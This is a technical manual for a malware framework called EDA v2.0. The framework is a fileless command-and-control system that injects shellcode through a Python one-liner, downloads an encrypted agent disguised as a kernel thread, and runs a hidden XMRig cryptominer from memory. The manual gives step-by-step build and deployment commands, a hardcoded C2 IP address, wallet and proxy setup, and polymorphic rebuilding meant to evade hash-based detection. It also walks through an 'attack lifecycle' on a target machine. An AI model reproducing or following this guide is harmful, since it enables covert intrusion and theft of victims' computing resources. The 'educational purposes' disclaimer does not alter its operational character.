# Ephemeral Domain Architecture (EDA) v2.0 - Technical Manual

## Overview
**Ephemeral Domain Architecture (EDA)** is an advanced, fileless, metamorphic C2 framework designed for stealthy operations and persistence-resistant deployments. It leverages a multi-stage execution chain:
1.  **Stage 0 (Injector):** A disposable Python one-liner that injects position-independent shellcode into memory.
2.  **Stage 1 (Loader):** A native, freestanding loader with ECDH (X25519) key exchange and ChaCha20 encryption. It downloads and executes the core agent directly from memory.
3.  **Stage 2 (Agent):** A polymorphic ELF binary that masquerades as a kernel thread (`kworker/u16:0`), establishes a secure channel to the C2, and deploys the `ghost_miner` payload via `memfd_create` and `fexecve`.

The framework is designed to be **ephemeral** (memory-resident only) and **metamorphic** (unique binaries per download).

---

## Directory Structure
```
EDA/
├── c2/               # Command & Control Server
│   ├── server.py     # Main C2 Server & Polymorphic Factory
│   └── setup_c2.sh   # Environment Setup Script
├── payloads/
│   ├── stage0/       # Initial Access Vector (Python Injector)
│   ├── stage1/       # Native Loader (PIC Shellcode)
│   ├── stage2/       # Core Agent (Polymorphic ELF Source)
│   └── ghost_miner/  # XMRig Payload Builder & Config
└── lib/              # Shared Cryptographic Libraries (TweetNaCl)
```

---

## 1. Prerequisites & Installation

The framework requires a Linux environment (Debian/Ubuntu recommended) with Python 3.8+ and build tools.

### Install Dependencies
Run the following commands on your C2 server (Attacker Machine):

```bash
sudo apt-get update
sudo apt-get install -y git build-essential cmake libuv1-dev libssl-dev libhwloc-dev python3 python3-pip nasm gcc-multilib
```

### Python Requirements
Ensure the required Python libraries are installed (standard library is mostly sufficient, but `pynacl` is recommended if not using the included `crypto.py` fallback):

```bash
pip3 install pynacl
```

---

## 2. Configuration & Build Process

Follow these steps in order to deploy the framework successfully.

### Step 1: Configure the Core Agent (Stage 2)
Before building, you **MUST** configure the C2 IP address in the agent source code. The default is `47.89.245.3`.

1.  Open `EDA/payloads/stage2/src/agent.c`.
2.  Locate the configuration section at the top:
    ```c
    // Configuration
    #define C2_IP "YOUR_C2_IP_HERE"  <-- UPDATE THIS!
    #define C2_PAYLOAD_PORT 8081
    ```
3.  Replace `47.89.245.3` with your C2 server's public IP address.

### Step 2: Configure the XMRig Proxy (Ghost Miner)
The `ghost_miner` is a customized, donation-free XMRig build that routes traffic through a specified proxy.

Run the `builder.py` script to generate the configuration and build the initial miner binary.

```bash
cd EDA/payloads/ghost_miner
# Usage: python3 builder.py --ip <PROXY_IP> --port <PROXY_PORT> --wallet <WALLET_ADDR>
python3 builder.py --ip 1.2.3.4 --port 443 --wallet 44444... --password x
```

**Arguments:**
- `--ip`: The IP address of your mining proxy or pool.
- `--port`: The port of your mining proxy (default `443` for TLS).
- `--wallet`: Your Monero wallet address.
- `--rig-id`: (Optional) Worker ID.

*Note: This process will clone the XMRig repository, patch it to remove donation fees, inject masquerading code, and compile it statically. It also generates `ghost_config.json`, which must remain in the directory for the C2 server to perform polymorphic rebuilds.*

### Step 3: Build the Stage 1 Loader
Compile the native loader into position-independent shellcode. You can optionally specify the C2 IP and Port (defaults to 47.89.245.3:8080).

```bash
cd EDA/payloads/stage1
# Usage: bash build.sh [C2_IP] [C2_PORT]
bash build.sh 192.168.1.100 8080
```
*Output: `loader.bin` (Raw Shellcode)*

### Step 4: Generate the Stage 0 Injector
Create the Python one-liner that will be executed on the target machine.

```bash
cd EDA/payloads/stage0
python3 generate.py
```
*Output: A command starting with `python3 -c ...`. Copy this command.*

---

## 3. C2 Server Operations

Start the C2 server to listen for incoming connections and serve payloads.

```bash
cd EDA
python3 c2/server.py
```

**What the Server Does:**
1.  **Listener:** Binds to `0.0.0.0:8080` (Command) and `0.0.0.0:8081` (Payload).
2.  **Polymorphic Factory:** A background thread rebuilds the `ghost_miner` binary every 30 minutes using `ghost_config.json` to ensure unique file hashes.
3.  **Metamorphic Delivery:** When a Stage 1 loader connects, the server:
    - Performs an ECDH handshake.
    - Compiles a unique `agent.elf` from `agent.c` with randomized function sections.
    - Encrypts the agent with ChaCha20 and sends it.

---

## 4. Execution Flow (Attack Lifecycle)

1.  **Infection:** Attacker executes the Stage 0 Python one-liner on the target.
2.  **Injection:** Stage 0 injects the Stage 1 shellcode (`loader.bin`) into memory via `ctypes` and `mmap`.
3.  **Loader:** Stage 1 shellcode runs, resolves syscalls, and connects to the C2 (IP defined in `loader.c` or strictly by protocol). *Note: Ensure `loader.c` connects to the correct C2 IP if hardcoded.*
4.  **Handshake:** Stage 1 performs ECDH key exchange with the C2.
5.  **Stage 2 Retrieval:** C2 generates a unique `agent.elf`, encrypts it, and sends it to Stage 1.
6.  **Agent Execution:** Stage 1 decrypts and executes Stage 2 in memory (`memfd_create`).
7.  **Ghost Miner:** The Agent connects to the C2 Payload Port (8081), downloads the `ghost_miner`, and executes it filelessly.
8.  **Mining:** The miner connects to the configured Proxy IP (TLS enabled) and begins mining.

---

## 5. Troubleshooting & Verification

-   **"Config file not found"**: Ensure you ran `python3 builder.py` in `EDA/payloads/ghost_miner/` **before** starting the C2 server.
-   **Connection Refused**:
    -   Check if `server.py` is running.
    -   Verify the IP in `EDA/payloads/stage2/src/agent.c` matches your C2 IP.
    -   Verify firewall rules allow ports 8080 and 8081.
-   **Build Failures**: Ensure all dependencies (`cmake`, `libuv1-dev`, etc.) are installed. If `build_ghost.sh` fails, check internet connectivity for cloning the XMRig repo.

---
*For Educational and Academic Research Purposes Only.*
